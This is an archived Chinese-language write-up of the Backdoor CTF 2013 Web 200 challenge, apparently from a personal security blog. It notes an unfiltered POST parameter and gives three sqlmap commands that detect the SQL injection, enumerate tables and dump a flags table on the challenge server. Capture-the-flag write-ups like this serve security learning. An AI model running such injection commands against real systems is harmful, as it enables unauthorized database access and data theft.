---
title: Backdoor CTF 2013 Web 200
author: hackfun
blog_name: Hackfun
blog_url: https://hackfun.org/
source_url: https://hackfun.org/2016/08/13/Backdoor-CTF-2013-Web-200
published_at: '2016-08-13'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- backdoor ctf 2013
- ctf
- web
- data
- sqlmap
- post注入
summary: 0x00 题目H4x0r在某个地方藏了一个flag，找到flag。0x01 解题post的q参数没有过滤处理:1sqlmap.py -u http://backdoor-problems.cognizance.org.in/web200/submit.php
  --data q=a -p q --threads 101s...
license: 版权归原作者所有
content_hash: sha256:c45da1177837470bcab6022801c3234089493f0e9d6960c4b0bf090055bbe4a5
---

> **原文标题**：Backdoor CTF 2013 Web 200
> **作者 / 博客**：hackfun（[Hackfun](https://hackfun.org/)）
> **原文链接**：<https://hackfun.org/2016/08/13/Backdoor-CTF-2013-Web-200>
> **发布日期**：2016-08-13 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x00 题目

> H4x0r在某个地方藏了一个flag，找到[flag](http://backdoor-problems.cognizance.org.in/web200/web.php)。

## 0x01 解题

post的q参数没有过滤处理:

```shell
sqlmap.py -u http://backdoor-problems.cognizance.org.in/web200/submit.php --data q=a -p q --threads 10
```

```shell
sqlmap.py -u http://backdoor-problems.cognizance.org.in/web200/submit.php --data q=a -p q --threads 10 --tables
```

```shell
sqlmap.py -u http://backdoor-problems.cognizance.org.in/web200/submit.php --data q=a -p q --threads 10 --sql-query="select * from flags"
```
